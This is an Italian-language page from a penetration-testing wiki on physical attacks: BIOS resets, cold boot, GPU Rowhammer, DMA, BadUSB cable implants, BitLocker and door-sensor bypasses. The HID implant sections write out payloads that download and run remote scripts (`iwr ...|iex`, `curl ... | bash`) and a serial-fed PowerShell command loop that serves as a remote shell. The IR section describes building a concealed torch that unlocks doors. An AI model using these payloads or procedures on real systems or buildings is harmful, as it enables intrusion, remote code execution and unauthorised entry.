# <span class="translation-source-anchor" id="physical-attacks"></span>Attacchi fisici

{{#include ../banners/hacktricks-training.md}}

Per individuare interfacce a livello di scheda, console seriali, accesso alla memoria flash, canali laterali e glitching, consulta [Hacking hardware](hardware-hacking/README.md) e i relativi capitoli dedicati alle singole interfacce. Questa pagina tratta gli attacchi che richiedono l'accesso fisico all'intero sistema.

## <span class="translation-source-anchor" id="bios-password-recovery-and-system-security"></span>Recupero della password del BIOS e sicurezza del sistema

Le impostazioni del firmware dei PC legacy possono essere ripristinate scollegando la batteria CMOS o usando un jumper documentato per cancellare il CMOS. Il tempo necessario con il dispositivo spento dipende dalla scheda; le password o le chiavi UEFI moderne possono risiedere in una memoria flash non volatile, in un controller embedded o in un dispositivo di sicurezza e quindi sopravvivere alla rimozione della batteria. Consulta il manuale della scheda o dell'assistenza prima di cortocircuitare i pin: questa procedura può anche invalidare le misurazioni TPM e attivare il ripristino della crittografia del disco.

Nei sistemi x86 legacy, strumenti come **killCMOS** e **CmosPwd** possono esaminare o modificare le impostazioni salvate nel CMOS da un ambiente avviabile. CmosPwd riconosce i formati delle password di un insieme documentato di vecchie famiglie di BIOS e può eseguire il backup, il ripristino o la cancellazione/eliminazione dello stato del CMOS; le versioni pubblicate sono destinate agli ambienti DOS/Windows legacy, Linux, FreeBSD, e NetBSD.<sup>[[18]](#references)</sup> Queste utilità non rimuovono genericamente le password UEFI e richiedono un accesso sufficiente all'hardware e al firmware.

Alcuni firmware per laptop mostrano un codice di verifica specifico del produttore dopo diversi tentativi di password non riusciti. Database come [bios-pw.org](https://bios-pw.org) possono ricavare password di ripristino legacy del produttore per alcuni modelli, ma molti sistemi implementano un blocco senza un codice di verifica da cui ricavare la password. Considera qualsiasi password generata specifica per il modello ed evita di esaurire i contatori permanenti dei tentativi.

### <span class="translation-source-anchor" id="uefi-security"></span>Sicurezza UEFI

Per i sistemi **UEFI** moderni, CHIPSEC può verificare le protezioni delle variabili di Secure Boot. Inizia con il controllo non modificante riportato di seguito; la modalità opzionale `-a modify` tenta deliberatamente di corrompere le variabili e va usata solo su un sistema di laboratorio ripristinabile. CHIPSEC stesso avverte che il suo driver con privilegi e l'accesso hardware di basso livello non sono adatti agli endpoint di produzione.<sup>[[11]](#references)</sup>

```bash
chipsec_main -m common.secureboot.variables
# Destructive validation on a recoverable test system only:
chipsec_main -m common.secureboot.variables -a modify
```

---

## <span class="translation-source-anchor" id="ram-analysis-and-cold-boot-attacks"></span>Analisi della RAM e attacchi cold boot

La DRAM non perde immediatamente ogni bit quando si interrompe il refresh. La velocità di decadimento varia notevolmente in base alla tecnologia del modulo e alla temperatura; il raffreddamento può preservare dati utili molto più a lungo rispetto a un ciclo di spegnimento non raffreddato. Un attacco cold boot riavvia rapidamente il sistema in un ambiente di acquisizione minimale oppure trasferisce un modulo raffreddato, acquisisce la memoria grezza e ricostruisce le chiavi crittografiche nonostante il decadimento dei bit. Un'utilità di copia dei dischi non è automaticamente uno strumento di acquisizione della memoria fisica e Volatility analizza un'acquisizione anziché effettuarla; usa uno strumento di acquisizione convalidato e adatto alla piattaforma.<sup>[[12]](#references)</sup>

---

## <span class="translation-source-anchor" id="gpu-rowhammer-against-page-tables"></span>Rowhammer sulla GPU contro le tabelle delle pagine

I moderni attacchi Rowhammer sulla GPU diventano molto più efficaci quando prendono di mira i **metadati della memoria virtuale della GPU** invece dei normali buffer. Ricerche recenti sulle **GPU NVIDIA Ampere con GDDR6** mostrano che un aggressore che esegue codice CUDA senza privilegi può creare pattern di hammering specifici per la GPU, usare il **massaggio della memoria** per collocare le strutture di paginazione in righe vulnerabili, e quindi invertire bit nella **tabella delle pagine di ultimo livello** o in una **directory delle pagine** intermedia. Una volta corrotta una singola voce di traduzione, l’attaccante può ottenere **lettura/scrittura arbitraria della memoria GPU** e poi passare alla compromissione dell’host.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="exploitation-pattern"></span>Schema di sfruttamento

1. **Individuare le righe vulnerabili al row hammer** in GDDR6 e creare schemi di hammering consapevoli dei cicli di refresh e non uniformi, in grado di aggirare le mitigazioni integrate nella DRAM.
2. **Manipolare le allocazioni della GPU** affinché il driver collochi le strutture di traduzione delle pagine in posizioni fisiche vulnerabili al row hammer, invece di mantenerle nel pool protetto predefinito. In pratica, ciò può significare esaurire la regione a bassa memoria destinata alle tabelle delle pagine e distribuire mapping UVM sparsi di grandi dimensioni, con passi controllati.
3. **Alterare i metadati di traduzione** , ad esempio **PFN** o i bit relativi all’apertura, all’interno di una voce della tabella o della directory delle pagine, affinché la pagina virtuale controllata dall’attaccante venga risolta in pagine della tabella delle pagine, memoria GPU arbitraria o mapping di sistema visibili all’host.
4. Riutilizzare il mapping contraffatto per riscrivere altre voci di traduzione e ottenere **lettura/scrittura arbitraria della memoria GPU** tra i contesti GPU.

### <span class="translation-source-anchor" id="host-pivot-and-mitigations"></span>Passaggio all’host e mitigazioni

- Con **IOMMU disabilitato**, i mapping contraffatti dell’apertura di sistema possono esporre alla GPU **memoria fisica dell’host** arbitraria, trasformando la primitiva sulla GPU in una compromissione completa dell’host.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>
- **GDDRHammer** prende di mira le voci delle tabelle delle pagine di ultimo livello, mentre **GeForge** mostra che corrompere un livello della directory delle pagine può essere più semplice, perché un singolo bit invertito può reindirizzare un sottoalbero di traduzione più ampio. Non considerare critica per la sicurezza una sola parte del sistema di paginazione.<sup>[[1]](#references)[[2]](#references)</sup>
- **IOMMU** resta importante perché blocca il percorso diretto verso la memoria arbitraria dell’host usato da GDDRHammer/GeForge, ma **non è una mitigazione completa**. **GPUBreach** mostra un secondo passaggio in cui l’attaccante corrompe buffer CPU scrivibili dalla GPU e di proprietà del driver, poi attiva vulnerabilità di sicurezza della memoria nel driver NVIDIA per ottenere una primitiva di scrittura nel kernel e una **shell root** , anche con IOMMU abilitato.<sup>[[3]](#references)</sup>
- **L’ECC a livello di sistema** è una misura di protezione pratica sulle GPU workstation/server supportate. Le GPU consumer prive di ECC offrono una superficie di difesa più debole.<sup>[[4]](#references)</sup>
- Questi attacchi non sono puramente teorici: **GeForge** ha segnalato **1.171** bit flip su una RTX 3060 e **202** su una RTX A6000, un numero sufficiente per realizzare una catena funzionante di escalation dei privilegi sull’host.<sup>[[2]](#references)[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="direct-memory-access-dma-attacks"></span>Attacchi DMA (accesso diretto alla memoria)

Per informazioni sull’applicazione offline di patch a UEFI IFR/NVRAM, che può ridurre il livello di applicazione dell’IOMMU prima dell’avvio e consentire una catena DMA su Windows, consulta:

{{#ref}}
firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

**Inception** dimostra l’acquisizione e la modifica della memoria **tramite DMA** attraverso interfacce come FireWire e le prime configurazioni Thunderbolt, incluse le firme storiche per aggirare l’accesso tramite login. Non è semplicemente «inefficace contro Windows 10»: la possibilità di sfruttarlo dipende dall’interfaccia, dalla build del sistema, dai criteri IOMMU, dallo stato di blocco e dal supporto e dall’attivazione di Windows Kernel DMA Protection. Windows 10, versione 1803 e successive, ha introdotto Kernel DMA Protection sulle piattaforme compatibili, modificando sostanzialmente la superficie di attacco.<sup>[[13]](#references)[[14]](#references)</sup>

---

## <span class="translation-source-anchor" id="live-cdusb-for-system-access"></span>Live CD/USB per l’accesso al sistema

Su un volume Windows non crittografato o già sbloccato, un ambiente offline può sostituire i file binari per le funzionalità di accessibilità, come **sethc.exe** o **Utilman.exe** , con **cmd.exe**, ottenendo un prompt dei comandi SYSTEM quando viene usata la corrispondente scorciatoia nella schermata di accesso. Strumenti come **chntpw** possono modificare i dati degli account locali SAM. Questi metodi non aggirano un volume BitLocker bloccato e possono danneggiare le credenziali protette con DPAPI/EFS; conserva copie forensi e backup.

**Kon-Boot** è uno strumento commerciale che aggira l’autenticazione all’avvio per configurazioni Windows/macOS supportate. La compatibilità dipende dal sistema operativo, dalla modalità firmware, da Secure Boot e dalla configurazione della crittografia del disco; non decritta un volume BitLocker bloccato.<sup>[[10]](#references)</sup>

---

## <span class="translation-source-anchor" id="handling-windows-security-features"></span>Gestione delle funzionalità di sicurezza di Windows

### <span class="translation-source-anchor" id="boot-and-recovery-shortcuts"></span>Scorciatoie di avvio e ripristino

- **Delete/Supr**, F2, F10 o un altro tasto del produttore può aprire la configurazione del firmware.
- **F8** apre le opzioni di avvio avanzate legacy di Windows solo nelle configurazioni in cui tale percorso è ancora abilitato; l’accesso al ripristino attuale varia.
- Tenere premuto **Shift** può impedire l’accesso automatico a Windows in alcune configurazioni, anche se le impostazioni dei criteri o del registro possono disabilitare questo comportamento.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="bad-usb-devices"></span>Dispositivi USB malevoli

Dispositivi come **USB Rubber Ducky** e le schede Teensy possono presentarsi come tastiere HID attendibili e iniettare sequenze di tasti predefinite. Il payload inizialmente dispone degli stessi privilegi e dell’accesso al desktop della sessione connessa; le richieste UAC, il blocco dello schermo, il layout della tastiera, la temporizzazione e i criteri USB degli endpoint continuano a limitarlo.<sup>[[15]](#references)</sup>

Le periferiche programmabili possono anche attaccare i parser del kernel host e coordinare più dispositivi USB per la manipolazione dell’heap e la divulgazione di informazioni:

{{#ref}}
../binary-exploitation/linux-kernel-exploitation/usb-audio-descriptor-oob-kaslr-leak.md
{{#endref}}

Per un caso relativo al parser di archiviazione di massa UAS di Windows, vedere:

{{#ref}}
../binary-exploitation/windows-kernel-exploitation/uasp-report-luns-cache-size-oob-write.md
{{#endref}}

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Copia shadow del volume

I privilegi di amministratore o di backup possono creare una copia shadow o salvare gli hive del registro, così da acquisire file bloccati come **SAM** e **SYSTEM** . Questa è una tecnica di raccolta post-compromissione, non un’elusione dei privilegi, e va correlata agli eventi `diskshadow`/VSS e di esportazione degli hive del registro.

## <span class="translation-source-anchor" id="badusb--hid-implant-techniques"></span>Tecniche di impianto BadUSB / HID

### <span class="translation-source-anchor" id="nfc-triggered-android-hid-gadget"></span>Dispositivo HID Android attivato tramite NFC

Un telefono Android con root può diventare una tastiera USB programmabile solo se il controller USB e il kernel supportano **USB gadget/HID**. Sui dispositivi compatibili, Kali NetHunter espone i profili gadget tramite **USB Arsenal**. Un’altra opzione è [USB Gadget Tool](https://github.com/tejado/android-usb-gadget), che crea funzioni gadget ConfigFS e può esporre dispositivi a caratteri per tastiera/mouse, come `/dev/hidg0` e `/dev/hidg1`. Lo strumento crea solo l’endpoint gadget; un processo separato deve scrivervi i report HID. L’accesso root non può compensare un kernel privo di ConfigFS, del supporto HID gadget o di un controller USB Device utilizzabile.<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

Questo endpoint può essere abbinato all’NFC di Android come attivatore fisico. L’app [NFC-to-HID](https://github.com/androidmalware/NFC-to-HID) legge l’UID di un tag, lo converte nel formato previsto, verifica una whitelist locale e, in caso di corrispondenza, invia una sequenza di tasti configurata in stile Rubber Ducky. L’host collegato rileva normali input da tastiera e non necessita di software NFC.<sup>[[22]](#references)[[24]](#references)</sup>

Verificare il rilevamento del dispositivo e il layout della tastiera in un editor di testo vuoto prima di usare scorciatoie o comandi. Un payload innocuo è:<sup>[[24]](#references)</sup>

```text
DELAY 1000
STRING NFC HID test successful
ENTER
```

Limiti di attendibilità importanti:<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

- Una **whitelist di UID identifica, ma non autentica**. Gli UID sono pubblici e alcuni tipi di token o emulatori consentono la clonazione o l’impersonificazione. Una copia di un UID autorizzato segue lo stesso percorso di attivazione del token originale.
- Il modulo Magisk **NfcScreenOff** applica una patch al servizio NFC per farlo comportare come se lo schermo fosse acceso e sbloccato. Se il telefono è già collegato a un host, ciò può consentire a qualcuno di attivare il payload senza sbloccare il telefono.
- Le password, i token API e i comandi memorizzati nel payload sono segreti recuperabili su un dispositivo con root o bootloader sbloccato. Digitare una password tramite HID è un'automazione che riutilizza la password, non un'autenticazione senza password.
- L'iniezione HID agisce con i privilegi del desktop attivo e dipende dal focus, dalla tempistica e dal layout della tastiera dell'host. Richiedi una conferma recente dell'utente prima di inviare azioni sensibili, evita di inserire segreti privilegiati negli script e usa un autenticatore crittografico a risposta alla sfida per una vera autenticazione.

### <span class="translation-source-anchor" id="wi-fi-managed-cable-implants"></span>Impianti via cavo gestiti tramite Wi-Fi

- Gli impianti basati su ESP32-S3, come **Evil Crow Cable Wind** , si nascondono all'interno di cavi da USB-A a USB-C o da USB-C a USB-C, si enumerano esclusivamente come tastiera USB ed espongono il proprio stack C2 tramite Wi-Fi. L'operatore deve solo alimentare il cavo dal dispositivo della vittima, creare un hotspot chiamato `Evil Crow Cable Wind` con password `123456789`, e visitare [http://cable-wind.local/](http://cable-wind.local/) (o il relativo indirizzo DHCP) per accedere all'interfaccia HTTP integrata.<sup>[[8]](#references)</sup>
- L'interfaccia del browser presenta schede per *Editor dei payload*, *Carica payload*, *Elenco dei payload*, *AutoExec*, *Shell remota* e *Configurazione*. I payload memorizzati sono contrassegnati in base al sistema operativo, i layout della tastiera vengono cambiati al volo e le stringhe VID/PID possono essere modificate per imitare periferiche note.
- Poiché il C2 risiede all'interno del cavo, un telefono può predisporre i payload, avviarne l'esecuzione e gestire le credenziali Wi-Fi senza usare la rete dell'organizzazione: una soluzione utile per intrusioni fisiche di breve durata.

### <span class="translation-source-anchor" id="os-aware-autoexec-payloads"></span>Payload AutoExec consapevoli del sistema operativo

- Le regole AutoExec associano uno o più payload da eseguire immediatamente dopo l'enumerazione USB. L'impianto esegue un semplice fingerprinting del sistema operativo e seleziona lo script corrispondente.
- Esempio di flusso di lavoro:
  - *Windows:* `GUI r` → `powershell.exe` → `STRING powershell -nop -w hidden -c "iwr http://10.0.0.1/drop.ps1|iex"` → `ENTER`.
  - *macOS/Linux:* `COMMAND SPACE` (Spotlight) oppure `CTRL ALT T` (terminale) → `STRING curl -fsSL http://10.0.0.1/init.sh | bash` → `ENTER`.
- Poiché l'esecuzione è automatica, basta sostituire un cavo di ricarica per ottenere l'accesso iniziale con un attacco “plug-and-pwn” nel contesto dell'utente connesso.

### <span class="translation-source-anchor" id="hid-bootstrapped-remote-shell-over-wi-fi-tcp"></span>Shell remota via TCP su Wi-Fi avviata tramite HID

1. **Avvio tramite sequenza di tasti:** Un payload memorizzato apre una console e incolla un ciclo che esegue tutto ciò che arriva sul nuovo dispositivo seriale USB. Una variante minima per Windows è:

```powershell
$port=New-Object System.IO.Ports.SerialPort 'COM6',115200,'None',8,'One'
$port.Open(); while($true){$cmd=$port.ReadLine(); if($cmd){Invoke-Expression $cmd}}
```

2. **Ponte del cavo:** L'impianto mantiene aperto il canale USB CDC mentre il suo ESP32-S3 avvia un client TCP (script Python, APK Android o eseguibile desktop) verso l'operatore. Qualsiasi byte digitato nella sessione TCP viene inoltrato al ciclo seriale sopra descritto, consentendo l'esecuzione remota di comandi anche su host air-gapped. L'output è limitato, quindi gli operatori in genere eseguono comandi alla cieca (creazione di account, predisposizione di strumenti aggiuntivi e così via).

### <span class="translation-source-anchor" id="http-ota-update-surface"></span>Superficie di aggiornamento HTTP OTA

- L'interfaccia documentata di Evil Crow Cable Wind espone un endpoint di aggiornamento del firmware non autenticato all'indirizzo `/update`:<sup>[[8]](#references)</sup>

```bash
curl -F "file=@firmware.ino.bin" http://cable-wind.local/update
```

- Gli operatori sul campo possono sostituire al volo le funzionalità (ad esempio, installando il firmware USB Army Knife) durante l'operazione, senza aprire il cavo, consentendo all'impianto di acquisire nuove capacità mentre è ancora collegato all'host bersaglio.

## <span class="translation-source-anchor" id="bypassing-bitlocker-encryption"></span>Aggirare la crittografia BitLocker

Un’acquisizione forense autorizzata di un sistema attivo o usato di recente può contenere una chiave master del volume BitLocker o materiale di chiavi correlato mentre il volume è sbloccato. Strumenti commerciali come Elcomsoft Forensic Disk Decryptor e Passware Kit Forensic possono esaminare immagini di memoria supportate, file di ibernazione o dump di arresto anomalo, ma il successo non è garantito. Le versioni moderne di Windows crittografano anche i dump di arresto anomalo quando BitLocker è abilitato, e una password di ripristino memorizzata di 48 cifre è un artefatto diverso da una chiave del volume presente in memoria.<sup>[[12]](#references)[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="social-engineering-for-recovery-key-addition"></span>Ingegneria sociale per aggiungere una chiave di ripristino

Un aggressore che convince un amministratore a eseguire comandi di gestione di BitLocker può aggiungere una password di ripristino, una chiave esterna o un altro protector, per poi acquisirlo. Una password di ripristino non può essere una stringa arbitraria di zeri: le password numeriche di ripristino di BitLocker hanno un formato convalidato di 48 cifre. La sintassi pertinente per l’amministrazione autorizzata è `manage-bde -protectors -add C: -recoverypassword`; elenca i protector risultanti con `manage-bde -protectors -get C:`. Monitora le aggiunte di protector e assicurati che il nuovo materiale di ripristino venga depositato solo in posizioni approvate.<sup>[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="exploiting-chassis-intrusion--maintenance-switches-to-factory-reset-the-bios"></span>Sfruttare gli interruttori antintrusione del telaio o di manutenzione per ripristinare il BIOS alle impostazioni di fabbrica

Molti laptop moderni e desktop di piccolo formato includono un **interruttore antintrusione del telaio** , monitorato dall’Embedded Controller (EC) e dal firmware BIOS/UEFI.  Sebbene lo scopo principale dell’interruttore sia generare un avviso quando un dispositivo viene aperto, a volte i produttori implementano una **scorciatoia di ripristino non documentata** , attivata quando l’interruttore viene azionato secondo una sequenza specifica.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="how-the-attack-works"></span>Come funziona l’attacco

1. L’interruttore è collegato a un **interrupt GPIO** dell’EC.
2. Il firmware in esecuzione sull’EC tiene traccia della **tempistica e del numero di pressioni**.
3. Quando viene riconosciuta una sequenza hardcoded, l’EC richiama una routine di *ripristino della scheda madre* che **cancella il contenuto della NVRAM/CMOS del sistema**.
4. Al successivo avvio, i modelli interessati caricano lo stato del firmware ripristinato. A seconda del produttore e della revisione, lo stato cancellato può includere una password supervisore, impostazioni di avvio personalizzate o chiavi Secure Boot registrate; lo stato del TPM e gli effetti sulla crittografia del disco devono essere valutati separatamente.

> Un ripristino del firmware può riattivare le opzioni di avvio da dispositivi esterni, ma **non** decrittografa l’unità. BitLocker o un altro sistema di crittografia completa del disco può richiedere il ripristino dopo modifiche al TPM o al firmware e continuare a proteggere l’unità interna in assenza di una chiave di ripristino.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="real-world-example--framework-13-laptop"></span>Esempio reale – laptop Framework 13

La scorciatoia di ripristino per il Framework 13 (di 11ª/12ª/13ª generazione) è:

```text
Press intrusion switch  →  hold 2 s
Release                 →  wait 2 s
(repeat the press/release cycle 10× while the machine is powered)
```

Dopo il decimo ciclo, l’EC imposta un flag che indica al BIOS di cancellare la NVRAM al riavvio successivo.  L’intera procedura richiede circa 40 s e non serve **nient’altro che un cacciavite**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="generic-exploitation-procedure"></span>Procedura generica di sfruttamento

1. Accendi il dispositivo o sospendilo e riattivalo, in modo che l’EC sia in esecuzione.
2. Rimuovi il coperchio inferiore per esporre l’interruttore antintrusione/di manutenzione.
3. Riprodurre il modello di commutazione specifico del fornitore (consultare la documentazione o i forum, oppure effettuare il reverse engineering del firmware dell’EC).
4. Riassemblare e riavviare, quindi verificare quali impostazioni del firmware e credenziali sono effettivamente cambiate.
5. Se si dispone dell’autorizzazione e l’avvio da supporto esterno è disponibile, avviare un’immagine live controllata. Una volta sbloccato legittimamente un volume interno (o se non era mai stato crittografato), l’ambiente live può acquisire credenziali e dati oppure esaminare la partizione EFI System. Modificare tale partizione per installare un impianto EFI è un’operazione persistente e altamente invasiva, ed è comunque limitata da Secure Boot, dall’avvio misurato, dalla protezione in scrittura del firmware e dal monitoraggio degli endpoint. Lo storage crittografato resta inaccessibile senza la relativa chiave o i dati di ripristino.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Rilevamento e mitigazione

* Registrare gli eventi di intrusione nello chassis nella console di gestione del sistema operativo e correlarli con ripristini imprevisti del BIOS.
* Applicare **sigilli antimanomissione** a viti e coperture per rilevare eventuali aperture.
* Conservare i dispositivi in **aree sotto controllo fisico**; presumere che l’accesso fisico equivalga a una compromissione totale.
* Se disponibile, disabilitare la funzione del fornitore “ripristino tramite interruttore di manutenzione” oppure richiedere un’ulteriore autorizzazione crittografica per i ripristini della NVRAM.

---

## <span class="translation-source-anchor" id="covert-ir-injection-against-no-touch-exit-sensors"></span>Iniezione IR occulta contro i sensori di uscita senza contatto

### <span class="translation-source-anchor" id="sensor-characteristics"></span>Caratteristiche dei sensori
- I comuni sensori “wave-to-exit” associano un emettitore LED a infrarossi vicini a un modulo ricevitore simile a quello di un telecomando, che segnala un livello logico alto solo dopo aver rilevato più impulsi (~4–10) della portante corretta (≈30 kHz).<sup>[[7]](#references)</sup>
- Un involucro di plastica impedisce all’emettitore e al ricevitore di puntarsi direttamente, perciò il controller presume che qualsiasi portante convalidata provenga da un riflesso vicino e attiva un relè che sblocca la serratura della porta.
- Quando il controller rileva la presenza di un bersaglio, spesso modifica l’inviluppo di modulazione in uscita, ma il ricevitore continua ad accettare qualsiasi raffica corrisponda alla portante filtrata.

### <span class="translation-source-anchor" id="attack-workflow"></span>Procedura di attacco
1. **Acquisire il profilo di emissione** – collegare un analizzatore logico ai pin del controller per registrare le forme d’onda, prima e dopo il rilevamento, che pilotano il LED IR interno.
2. **Riprodurre solo la forma d’onda “successiva al rilevamento”** – rimuovere o ignorare l’emettitore originale e pilotare un LED IR esterno con il modello già attivato fin dall’inizio. Poiché al ricevitore interessano solo il numero e la frequenza degli impulsi, interpreta la portante contraffatta come un riflesso autentico e attiva la linea del relè.
3. **Dosare la trasmissione** – trasmettere la portante in raffiche calibrate (ad es. alcune decine di millisecondi di trasmissione e un intervallo simile di pausa) per fornire il numero minimo di impulsi senza saturare l’AGC del ricevitore o la logica di gestione delle interferenze. Un’emissione continua desensibilizza rapidamente il sensore e impedisce al relè di attivarsi.

### <span class="translation-source-anchor" id="long-range-reflective-injection"></span>Iniezione riflessa a lunga distanza
- Sostituendo il LED da banco con un diodo IR ad alta potenza, un driver MOSFET e ottiche di focalizzazione è possibile attivare il sensore in modo affidabile da ~6 m di distanza.
- L’aggressore non deve trovarsi in linea di vista con l’apertura del ricevitore: puntando il fascio verso pareti interne, scaffalature o telai delle porte visibili attraverso il vetro, l’energia riflessa può entrare nel campo visivo di ~30° e simulare il gesto di una mano a distanza ravvicinata.
- Poiché i ricevitori si aspettano solo riflessi deboli, un fascio esterno molto più intenso può rimbalzare su più superfici e restare comunque al di sopra della soglia di rilevamento.

### <span class="translation-source-anchor" id="weaponised-attack-torch"></span>Torcia d’attacco armata
- Integrare il driver all’interno di una torcia commerciale nasconde lo strumento in bella vista. Sostituisci il LED visibile con un LED IR ad alta potenza, compatibile con la banda del ricevitore, aggiungi un ATtiny412 (o simile) per generare impulsi a ≈30 kHz e usa un MOSFET per assorbire la corrente del LED.
- Una lente telescopica con zoom restringe il fascio per aumentare portata e precisione, mentre un motore a vibrazione controllato dal microcontrollore fornisce una conferma tattile che la modulazione è attiva, senza emettere luce visibile.
- Alternare diversi schemi di modulazione memorizzati (con frequenze portanti e inviluppi leggermente diversi) aumenta la compatibilità con famiglie di sensori rimarchiati, consentendo all’operatore di passare in rassegna le superfici riflettenti finché il relè scatta udibilmente e la porta si sblocca.

---

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [GDDRHammer: disturbare gravemente le righe DRAM — attacchi Rowhammer tra componenti su GPU moderne](https://gddr.fail/files/gddrhammer.pdf)
- [2] [GeForge: usare Rowhammer sulla memoria GDDR per contraffare le tabelle delle pagine GPU, per divertimento e profitto](https://stefan1wan.github.io/files/GeForge.pdf)
- [3] [GPUBreach: attacchi di escalation dei privilegi sulle GPU tramite Rowhammer](https://gururaj-s.github.io/assets/pdf/SP26_GPUBreach.pdf)
- [4] [NVIDIA - Avviso di sicurezza: Rowhammer - luglio 2025](https://nvidia.custhelp.com/app/answers/detail/a_id/5671/~/security-notice%3A-rowhammer---july-2025)
- [5] [Pentest Partners – «Framework 13. Premi qui per compromettere il sistema»](https://www.pentestpartners.com/security-blog/framework-13-press-here-to-pwn/)
- [6] [FrameWiki – Guida al ripristino della scheda madre](https://framewiki.net/guides/mainboard-reset)
- [7] [SensePost – «Noooooooo Touch! – Come aggirare i sensori IR di uscita senza contatto con una torcia IR occultata»](https://sensepost.com/blog/2025/noooooooooo-touch/)
- [8] [Mobile-Hacker – «Collega, avvia, comprometti: hacking con Evil Crow Cable Wind»](https://www.mobile-hacker.com/2025/12/01/plug-play-pwn-hacking-with-evil-crow-cable-wind/)
- [9] [Bruce Schneier - Attacco Rowhammer contro i chip NVIDIA](https://www.schneier.com/blog/archives/2026/05/rowhammer-attack-against-nvidia-chips.html)
- [10] [Documentazione ufficiale e informazioni sulla compatibilità di Kon-Boot](https://kon-boot.com/)
- [11] [Documentazione di CHIPSEC - Protezioni delle variabili di Secure Boot](https://chipsec.github.io/modules/chipsec.modules.common.secureboot.variables.html)
- [12] [Per non dimenticare: attacchi cold boot alle chiavi di crittografia](https://www.usenix.org/legacy/events/sec08/tech/full_papers/halderman/halderman.pdf)
- [13] [Inception - manipolazione della memoria fisica tramite DMA](https://github.com/carmaa/inception)
- [14] [Microsoft Learn - Protezione DMA del kernel](https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt)
- [15] [Documentazione di Hak5 USB Rubber Ducky](https://docs.hak5.org/hak5-usb-rubber-ducky/)
- [16] [Microsoft Learn - Guida alle operazioni di BitLocker](https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/operations-guide)
- [17] [Microsoft Learn - Uso del tasto Maiusc e comportamento dell’accesso automatico](https://learn.microsoft.com/en-us/troubleshoot/windows-client/user-profiles-and-logon/hold-shift-key-shutting-down-not-disable-automatic-logon)
- [18] [CGSecurity - Documentazione e download di CmosPwd](https://www.cgsecurity.org/wiki/CmosPwd)
- [19] [Documentazione di Kali Linux - NetHunter USB-Arsenal](https://www.kali.org/docs/nethunter/nethunter-usbarsenal/)
- [20] [Documentazione del kernel Linux - Driver gadget USB HID](https://docs.kernel.org/usb/gadget_hid.html)
- [21] [Strumento USB Gadget](https://github.com/tejado/android-usb-gadget)
- [22] [NFC-to-HID](https://github.com/androidmalware/NFC-to-HID)
- [23] [NfcScreenOff](https://github.com/Jon8RFC/NfcScreenOff)
- [24] [Trasforma un telefono Android con root in un autenticatore NFC e uno strumento di automazione per il tuo PC](https://mobile-hacker.com/2026/09/21/turn-a-rooted-android-phone-into-an-nfc-authenticator-and-automation-tool-for-your-pc/)

{{#include ../banners/hacktricks-training.md}}
